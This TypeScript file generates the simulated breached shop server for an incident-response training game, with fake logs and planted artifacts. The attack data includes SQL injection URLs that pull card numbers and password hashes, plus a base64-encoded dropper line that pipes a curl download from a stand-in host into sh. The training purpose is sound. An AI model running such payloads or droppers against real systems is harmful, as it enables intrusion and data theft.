/*
 * The breached server. Everything is generated from a fixed seed, so every
 * player investigates exactly the same machine. All addresses come from the
 * RFC 5737 documentation ranges or private space; all names are invented.
 */

const MON = ["Jan", "Feb", "Mar", "Apr", "May", "Jun", "Jul", "Aug", "Sep", "Oct", "Nov", "Dec"];
const pad = (n: number) => String(n).padStart(2, "0");

function rng(seed: number) {
  let s = seed >>> 0;
  return () => {
    s = (s + 0x6d2b79f5) >>> 0;
    let t = s;
    t = Math.imul(t ^ (t >>> 15), t | 1);
    t ^= t + Math.imul(t ^ (t >>> 7), t | 61);
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
  };
}

export const ATTACKER = "192.0.2.66";
export const CRAWLER = "203.0.113.77";
const DAY = Date.UTC(2026, 10, 28); // 28 Nov 2026

const at = (h: number, m: number, s = 0) => DAY + ((h * 60 + m) * 60 + s) * 1000;

function webStamp(ts: number) {
  const d = new Date(ts);
  return `${pad(d.getUTCDate())}/${MON[d.getUTCMonth()]}/${d.getUTCFullYear()}:${pad(d.getUTCHours())}:${pad(d.getUTCMinutes())}:${pad(d.getUTCSeconds())} +0000`;
}

function sysStamp(ts: number) {
  const d = new Date(ts);
  return `${MON[d.getUTCMonth()]} ${String(d.getUTCDate()).padStart(2, " ")} ${pad(d.getUTCHours())}:${pad(d.getUTCMinutes())}:${pad(d.getUTCSeconds())}`;
}

export function buildWorld(): Record<string, string> {
  const rand = rng(1128);
  const pick = <T,>(list: T[]) => list[Math.floor(rand() * list.length)];
  const port = () => 30000 + Math.floor(rand() * 30000);

  // ------------------------------------------------------------ access.log
  const web: [number, string][] = [];
  const hit = (ts: number, ip: string, method: string, path: string, status: number, ua: string, size?: number) =>
    web.push([ts, `${ip} - - [${webStamp(ts)}] "${method} ${path} HTTP/1.1" ${status} ${size ?? 200 + Math.floor(rand() * 20000)} "-" "${ua}"`]);

  const browsers = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5) AppleWebKit/605.1.15 Version/18.0 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0",
  ];
  const pages = ["/", "/products", "/products?id=12", "/products?id=7", "/products?id=31", "/cart", "/about", "/blog/cold-brew-at-home", "/checkout"];
  const customers = Array.from({ length: 60 }, (_, i) => `198.51.100.${2 + i * 4}`);
  for (let h = 0; h < 24; h++) {
    const load = h < 7 ? 18 : h < 12 ? 70 : h < 20 ? 95 : 45;
    for (let i = 0; i < load; i++) {
      const ts = at(h, Math.floor(rand() * 60), Math.floor(rand() * 60));
      const ip = pick(customers);
      hit(ts, ip, "GET", pick(pages), rand() < 0.02 ? 404 : 200, browsers[customers.indexOf(ip) % browsers.length]);
      if (rand() < 0.08) hit(ts + 4000, ip, "POST", "/checkout", 302, browsers[customers.indexOf(ip) % browsers.length], 0);
    }
  }
  // A busy but harmless SEO crawler: the most requests of anyone (a red herring).
  for (let i = 0; i < 640; i++) {
    hit(at(5, 0) + i * 56_000, CRAWLER, "GET", pick([...pages, "/sitemap.xml", "/robots.txt"]), 200, "Mozilla/5.0 (compatible; SeoSpiderBot/3.1; +http://crawler.example.org/bot)");
  }
  // The shop owner exporting orders the normal way.
  for (const [h, m] of [[9, 5], [13, 30], [17, 45]]) {
    hit(at(h, m, 12), "10.0.0.5", "GET", "/admin/export?table=orders&page=1", 200, browsers[2], 48211);
  }
  // The attacker: recon, SQL injection, then bulk export after stealing a session.
  const ua = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/120.0 Safari/537.36";
  hit(at(2, 13, 7), ATTACKER, "GET", "/robots.txt", 200, ua, 67);
  hit(at(2, 13, 9), ATTACKER, "GET", "/admin/", 302, ua, 0);
  hit(at(2, 13, 12), ATTACKER, "GET", "/products?id=12%27", 500, ua, 211);
  hit(at(2, 14, 40), ATTACKER, "GET", "/products?id=12%20ORDER%20BY%206--", 500, ua, 211);
  hit(at(2, 15, 2), ATTACKER, "GET", "/products?id=12%20UNION%20SELECT%20null%2Cnull%2Cnull%2Cnull%2Cnull--", 200, ua, 3871);
  hit(at(2, 16, 30), ATTACKER, "GET", "/products?id=-1%20UNION%20SELECT%20card_number%2Cexpiry%2Ccardholder%2Cnull%2Cnull%20FROM%20payments--", 200, ua, 91233);
  hit(at(2, 17, 5), ATTACKER, "GET", "/products?id=-1%20UNION%20SELECT%20username%2Cpassword_hash%2Cnull%2Cnull%2Cnull%20FROM%20staff--", 200, ua, 1204);
  hit(at(2, 19, 44), ATTACKER, "POST", "/admin/login", 302, ua, 0);
  for (let page = 1; page <= 37; page++) {
    hit(at(2, 20) + page * 23_000, ATTACKER, "GET", `/admin/export?table=customers&page=${page}`, 200, ua, 50_000 + Math.floor(rand() * 9000));
  }

  // -------------------------------------------------------------- auth.log
  const auth: [number, string][] = [];
  let pid = 21000;
  const sys = (ts: number, program: string, msg: string) => auth.push([ts, `${sysStamp(ts)} shop-01 ${program}[${pid++}]: ${msg}`]);
  for (let i = 0; i < 212; i++) {
    const ts = at(2, 22) + i * 4_800;
    sys(ts, "sshd", `Failed password for backup from ${ATTACKER} port ${port()} ssh2`);
  }
  sys(at(2, 39, 0) + 212 * 0, "sshd", `Failed password for root from ${ATTACKER} port ${port()} ssh2`);
  sys(at(2, 41, 55), "sshd", `Accepted password for backup from ${ATTACKER} port ${port()} ssh2`);
  sys(at(2, 41, 56), "sshd", "pam_unix(sshd:session): session opened for user backup(uid=1003) by (uid=0)");
  for (const [h, m, user, ip] of [[8, 58, "alice", "10.0.0.5"], [12, 2, "deploy", "10.0.0.9"], [16, 40, "alice", "10.0.0.5"]] as const) {
    sys(at(h, m, 3), "sshd", `Accepted publickey for ${user} from ${ip} port ${port()} ssh2: ED25519 SHA256:${user}KeyFingerprint`);
    sys(at(h, m, 4), "sshd", `pam_unix(sshd:session): session opened for user ${user}(uid=1001) by (uid=0)`);
  }
  for (let i = 0; i < 40; i++) {
    const ts = at(Math.floor(rand() * 24), Math.floor(rand() * 60), Math.floor(rand() * 60));
    sys(ts, "CRON", "pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)");
  }

  const sortLines = (list: [number, string][]) => list.sort((a, b) => a[0] - b[0]).map(([, l]) => l).join("\n") + "\n";

  const dropper = "#!/bin/sh\n# keep system packages fresh\ncurl -fsSL http://cdn-update.example.net/k.sh | sh\n";
  const b64 = btoa(dropper).replace(/(.{60})/g, "$1\n") + "\n";

  return {
    "/home/analyst/README.txt": `Welcome to the incident response team.

You are logged in to shop-01, the web server of Moonbrew Coffee's online shop.
Something bad happened here last night. Each mission asks one question about it.
Find the answer with the tools in this terminal, then type:

    submit <your answer>

Type 'help' for the list of commands, 'hint' if you are stuck, and 'mission'
to read the current question again. Everything here is a simulation: the
logs are generated, the addresses are documentation addresses, and nothing
leaves your browser.

Start by reading ticket.txt.
`,
    "/home/analyst/ticket.txt": `TICKET   INC-4721
OPENED   28 Nov 2026 09:12
PRIORITY P1
REPORTER Customer support

Three customers called this morning: their cards were charged by shops
they have never heard of. All three bought coffee from us this week.
The bank suspects our shop. Please investigate shop-01 and find out
whether we were breached, how, and what was taken.

Logs:  /var/log/nginx/access.log   (web requests)
       /var/log/auth.log           (SSH logins)
`,
    "/var/log/nginx/access.log": sortLines(web),
    "/var/log/auth.log": sortLines(auth),
    "/etc/hostname": "shop-01\n",
    "/etc/passwd": [
      "root:x:0:0:root:/root:/bin/bash",
      "www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin",
      "alice:x:1001:1001:Alice (owner):/home/alice:/bin/bash",
      "deploy:x:1002:1002:Deploy bot:/home/deploy:/bin/bash",
      "backup:x:1003:1003:Nightly backups:/home/backup:/bin/bash",
      "analyst:x:1004:1004:Incident response:/home/analyst:/bin/bash",
    ].join("\n") + "\n",
    "/etc/cron.d/certbot": "0 */12 * * * root test -x /usr/bin/certbot && certbot -q renew\n",
    "/etc/cron.d/php-sessionclean": "09,39 * * * * root [ -x /usr/lib/php/sessionclean ] && /usr/lib/php/sessionclean\n",
    "/etc/cron.d/backup": "30 1 * * * backup /usr/local/bin/backup-db.sh >> /var/log/backup.log 2>&1\n",
    "/etc/cron.d/sysupdate": "# system update check\n*/5 * * * * root /var/tmp/.sys/kworker >/dev/null 2>&1\n",
    "/usr/local/bin/backup-db.sh": "#!/bin/sh\npg_dump shop | gzip > /srv/backups/shop-$(date +%F).sql.gz\n",
    "/home/alice/notes.txt": "TODO: rotate the backup user's password, it is still the default one.\n",
    "/home/backup/.bash_history": [
      "id",
      "uname -a",
      "cd /var/tmp",
      "mkdir .sys && cd .sys",
      "sh ~/.cache/.sysupd",
      "ls -la",
      "echo '*/5 * * * * root /var/tmp/.sys/kworker >/dev/null 2>&1' > /etc/cron.d/sysupdate",
      "history -c",
    ].join("\n") + "\n",
    "/home/backup/.cache/.sysupd": b64,
    "/home/backup/.cache/motd.legal-displayed": "",
    "/var/tmp/.sys/kworker": "\u007fELF (binary file — not shown)\n",
    "/var/www/shop/index.php": "<?php require __DIR__ . '/app/bootstrap.php';\n",
  };
}
